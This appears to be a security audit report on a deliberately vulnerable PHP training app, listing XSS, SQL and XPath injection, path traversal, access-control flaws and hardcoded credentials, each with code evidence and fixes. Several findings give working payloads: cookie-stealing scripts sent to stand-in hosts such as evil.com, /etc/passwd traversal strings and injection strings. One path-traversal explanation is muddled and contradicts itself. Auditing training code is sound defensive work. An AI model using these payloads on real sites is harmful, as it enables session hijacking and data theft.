
## challenges/single/AccessControlMatrix/index.php

### [HIGH] Reflected XSS in lesson output
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
...
$this->htmlContent .= $string;
```
- **Explanation**: The raw `$_POST['user']` value (and `$resource`, also unvalidated user input from line 69) is interpolated directly into HTML that is appended to `$this->htmlContent` and rendered to the browser without any HTML-encoding. An attacker who can induce a victim to submit a crafted POST (e.g., via an auto-submitting form on an attacker-controlled page) can execute arbitrary JavaScript in the victim's session context — e.g. `user=<img src=x onerror=alert(document.cookie)>` — enabling session hijacking or actions on behalf of the victim. The output should be escaped with `htmlspecialchars()` (and `$resource` validated against an allowlist).

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on delete action (business-layer access control bypass)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91-105`
- **CWE**: CWE-285 (Improper Authorization) / CWE-809
- **Evidence**:
```
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The `Delete` action performs no server-side role check. Whether the "Delete" button is rendered depends only on the client-side HTML (`showScreen2` hides it for non-admins), but any authenticated user (e.g., an employee) can POST `action=Delete` with an arbitrary `user` id and the server deletes that user (`deleteUser` is called unconditionally). An attacker tampers the hidden form parameter to delete arbitrary users or perform admin-only actions.

### [MEDIUM] IDOR — any user can view other users' sensitive data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:87-89, 202-243`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```
} elseif ($_POST['action'] == "View") {
    $this->showScreen3();
```
```
$userDetails = $this->getUsers($_POST['user']);
```
- **Explanation**: `showScreen3` uses the attacker-supplied `$_POST['user']` without verifying ownership or role. Any logged-in employee can submit `action=View` with another user's id and retrieve their street, city, phone, salary, credit card number (`cc_no`) and card limit.

### [MEDIUM] XSS via unescaped user data in HTML output
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:129, 161, 181, 207-243`
- **CWE**: CWE-79 (Cross-site Scripting)
- **Evidence**:
```
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
...
<h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
```
- **Explanation**: Database values (`first_name`, `last_name`, `role`, and all fields echoed in `showScreen3`) are interpolated into HTML without `htmlspecialchars` or output encoding. Any stored value containing `"><script>...` executes in other users' sessions (stored XSS), enabling session hijacking or action forgery.

### [LOW] Plaintext passwords in database
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:301, 305-322`
- **CWE**: CWE-256 (Unprotected Storage of Credentials)
- **Evidence**:
```
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
...
('employee', 'Larry', 'Stooge', 'larry', ...
```
- **Explanation**: Passwords are stored and compared in plaintext (`validateLogin` at line 265 compares raw values). A database compromise exposes all users' credentials directly.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via exception handling
- **File**: `challenges/single/FailOpenAuthentication/index.php:87-91`
- **CWE**: CWE-288
- **Evidence**:
```
                } catch (\Exception $e) {
                    // Because of the exception session
                    // is not deleted and Login in successful
                    $this->setCompleted(true);
                }
```
- **Explanation**: When authentication fails, the session is deleted only inside the `else` branch. If accessing `$_POST['password']` (or the comparison) throws an exception — e.g., by omitting the `password` parameter entirely, causing an undefined-index error/wrapper exception — the `deleteSessionData()` call is skipped. The attacker submits only `username=webgoat` (no `password`); the exception is caught, the session created at line 76 with the attacker-supplied username survives, and line 99 treats the user as logged in, marking the lesson complete. This grants authentication without valid credentials (intentional lesson flaw, but a real exploitable broken-authentication weakness).

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Broken Access Control — unprotected configuration page (forced browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64-67`
- **CWE**: CWE-284 / CWE-425 (Direct Request)
- **Evidence**:
```
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: Access to the administrative "configuration page" is gated only by the URL path: any unauthenticated user who navigates to a request ending in `/conf` gains access to the config screen (which advertises the ability to reset the admin password), with no session, role, or CSRF token check. This is the intended lesson vulnerability (forced browsing / missing authorization on a guessable URL), but in a real deployment it would allow any attacker to reach a sensitive admin function by guessing the URL.

Note: this is an intentionally vulnerable WebGoat-style training lesson; the weakness is by design and is exploitable exactly as the lesson intends.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded credentials in source code
- **File**: `challenges/single/ForgotPassword/index.php:32-34`
- **CWE**: CWE-798
- **Evidence**:
```
    const USERNAME = "admin";
    const FAV_COLOR = "green";
    const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The username and password are hardcoded directly in the source. Anyone with access to the repository/source can read the "secret" credentials without exploiting the intended lesson logic, defeating the purpose of the challenge and, if reused elsewhere, exposing real credentials.

### [LOW] Reflected user input in HTML output (XSS risk)
- **File**: `challenges/single/ForgotPassword/index.php:81-82`
- **CWE**: CWE-79
- **Evidence**:
```
                $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
                $this->htmlContent .= $message;
```
- **Explanation**: The `$_POST['username']` value is embedded into HTML output without escaping. Since output only occurs when `username == "admin"`, exploitation requires injecting via the `admin` string (e.g., `admin"><script>...` would fail the equality check), so practical exploitability is limited, but it is an unescaped reflection of user input into HTML that could become exploitable if the comparison logic changes.

## challenges/single/HTTPOnly/index.php

### [LOW] Session cookie set without HTTPOnly flag
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie `unique2u` holding a session-style token is set with the HTTPOnly flag explicitly set to `false`, making it readable via `document.cookie`. If JavaScript injection (XSS) occurs anywhere in the application, an attacker can exfiltrate the cookie value. Note: this appears intentional as the lesson's subject matter (the toggle at line 76 sets the flag correctly), but as shipped, the default state of the page exposes the cookie to script access.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Price tampering via client-controlled hidden field (parameter tampering)
- **File**: `challenges/single/HiddenFields/index.php:65`
- **CWE**: CWE-473 (PHP External Variable Modification) / CWE-602 (Client-Side Enforcement of Server-Side Security)
- **Evidence**:
```
$amountCharged = $_POST['quantity'] * $_POST['price'];
$this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

if ($_POST['price'] < 3000) {
    $this->setCompleted(true);
}
```
- **Explanation**: The server trusts the `price` parameter submitted by the client (originally a hidden form field). An attacker can intercept the request and set `price` to any value (e.g. `1`), causing the server to charge an arbitrary amount (`quantity * price`) and complete the "purchase"/lesson check. The price should be looked up server-side from a trusted source (e.g. a product catalog keyed by item ID) rather than accepted from the client.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected XSS via unsanitized user input echoed into HTML
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The `username` POST parameter is decoded and, apart from replacing newlines with `<br>`, is inserted verbatim into `htmlContent` and rendered as HTML. An attacker can submit e.g. `username=<script>alert(1)</script>` or `<img src=x onerror=alert(document.cookie)>` to execute arbitrary JavaScript in the context of any user who views the result, enabling session/cookie theft or defacement of the lesson page. The value should be HTML-escaped (`htmlspecialchars`) before being echoed.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via concatenated POST parameter
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$_POST['station']` (line 106) is passed unvalidated into `getWeatherInfo()` and concatenated directly into the SQL query. An attacker can submit e.g. `101 OR 1=1` (or stacked/UNION payloads depending on the DB layer) to read arbitrary records from the table. Impact: data exfiltration and potentially further manipulation depending on `jf::SQL` behavior.

### [MEDIUM] Reflected XSS in query echo
- **File**: `challenges/single/NumericSQLInjection/index.php:88-89`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: `$_POST['station']` is reflected into HTML without HTML-encoding. An attacker can craft a form/link that submits a station value such as `"><script>...</script>` to execute JavaScript in the victim's browser (stored/reflected XSS against the application session).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path traversal in file viewer (arbitrary file read)
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The `file` POST parameter is concatenated directly to the allowed directory with no canonicalization or basename check. An attacker submits `file=../../../../etc/passwd` (or an absolute path like `/etc/passwd`, since `.../files/` + `/etc/passwd` on most systems still resolves outside—actually `$allowedDir."/"."etc/passwd"`... absolute path works as `__DIR__/files//etc/passwd`? No—PHP concatenates, so `../../` traversal is the working vector) to read arbitrary files readable by the web server user, e.g. `/etc/passwd`, application configs, or files containing credentials. The only check is `file_exists()`, which does not restrict the path.

### [MEDIUM] Reflected XSS via file name and file contents
- **File**: `challenges/single/PathBasedAccessControl/index.php:91-92`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
$this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The attacker-controlled `$_POST['file']` value is echoed unescaped into the HTML page, so a POST request with `file=<script>...</script>` (pointing at an existing file, e.g. `./x`) injects arbitrary JavaScript that executes in the victim's browser when the response is rendered. Additionally, the contents of any traversed file are inserted raw into the page, enabling stored-style injection if the read file is attacker-controlled.

## challenges/single/SessionFixation/index.php

### [HIGH] Reflected/Stored XSS via unsanitized email content echoed into HTML
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
$this->htmlContent .= $emailContent;
```
- **Explanation**: `$_POST['content']` is stored verbatim in the session (line 79) and later echoed into the page's HTML content without any escaping. An attacker can submit an email body containing `<script>alert(1)</script>` (the only validation at line 76 is `strpos($_POST['content'], "?SID=")`, which the payload can easily include, e.g. `<script>document.location='?SID=x'</script>`). The malicious script persists in the session and is rendered on every visit to stage 2, executing arbitrary JavaScript in the victim's browser (session hijacking, credential theft).

### [LOW] Hardcoded credentials
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
const USERNAME = "Jane";
const PASSWORD = "tarzan";
```
- **Explanation**: Login credentials are hardcoded in source and also disclosed in the hints array (line 67). In a real application this would allow unauthorized access; here it is intentional for the lesson, so severity is low.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Weak obfuscation of authentication cookie allows forgery
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131`
- **CWE**: CWE-327 / CWE-347
- **Evidence**:
```php
private function encode($string)
{
    for ($i = 0; $i < strlen($string); $i++) {
        $string[$i] = chr(ord($string[$i]) + 1);
    }

    return strrev($string);
}
```
- **Explanation**: The authentication cookie is only "encoded" by shifting each character by one and reversing the string — a trivially reversible transformation with no secret key. An attacker who knows the username (`alice`, guessable/known) and the hardcoded salt can compute a valid cookie without ever logging in, achieving full authentication bypass as any user.

### [MEDIUM] Hardcoded credentials and salt in source code
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798
- **Evidence**:
```php
const USERNAME1 = "webgoat";
const USERNAME2 = "owasp";
const USERNAME3 = "alice";
const SALT = "12345";
```
- **Explanation**: Login credentials and the cookie salt are hardcoded, so anyone with access to the source (or who brute-forces the tiny salt space) can authenticate as any user or forge valid cookies.

### [LOW] Non-constant-time comparison for authentication cookie
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-208
- **Evidence**:
```php
if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
```
- **Explanation**: The cookie value is compared with PHP's loose `==` operator instead of `hash_equals()`, leaking comparison timing and being vulnerable to loose-comparison type juggling (`"0" == "0e..."` patterns) in some contexts.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643
- **Evidence**:
```
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The unsanitized `$_POST[username]` and `$_POST[pass]` values are concatenated directly into an XPath expression. An attacker can submit `username = ' or '1'='1` (or `'] | /* | /employees/employee['x='x`) to alter the query logic, bypass authentication, and return all employee records — including login IDs, account numbers, and salaries — leading to authentication bypass and full disclosure of the XML data store. Input should be quoted/escaped or the query built with parameterized APIs (e.g., `XPathEvaluator` with variables).

## challenges/single/XSS1/index.php

### [HIGH] Reflected XSS via unsanitized POST parameter in error message
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
```
- **Explanation**: The user-supplied `pin` value is echoed back into the HTML response without any output encoding. A POST with `pin=<script>document.location='http://evil/?c='+document.cookie</script>` (any non-numeric value passes the validation branch) injects arbitrary JavaScript that executes in the victim's browser, enabling session/cookie theft, credential harvesting, or page defacement. Note `is_numeric` does not strip `<`/`>` characters, so script tags reach the response. Use `htmlspecialchars($pin, ENT_QUOTES)` before echoing.

## challenges/single/XSS2/index.php

### [HIGH] Stored XSS via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<li>$message[message]</li>";
```
- **Explanation**: User-supplied `$_POST['message']` (line 65) is stored in the database without sanitization and later rendered directly into HTML without `htmlspecialchars()` or output encoding. An attacker submits a message like `<script>document.location='http://evil.com/?c='+document.cookie</script>`, which is persisted (stored XSS) and executes in the browser of every user who views the lesson page, enabling session hijacking, credential theft, or defacement. SQL use itself is parameterized, so injection is limited to the XSS payload.

## challenges/single/XSS3/index.php

### [HIGH] Reflected XSS via unsanitized user message
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
if (isset($_POST['submit'])) {
    $this->addMessage($_POST['message']);
}
```
- **Explanation**: The user-supplied `message` POST parameter is passed to `addMessage()` without any HTML-encoding or sanitization. Since `addMessage` stores/renders this content into the lesson's HTML output, an attacker can inject arbitrary JavaScript (e.g., `<script>document.location='http://evil/?c='+document.cookie</script>`). Any victim viewing the page containing the message executes the attacker's script in the context of the application, enabling session hijacking, credential theft, or defacement. This is intentional for the XSS lesson, but as shipped it remains an exploitable reflected/stored XSS in the code.
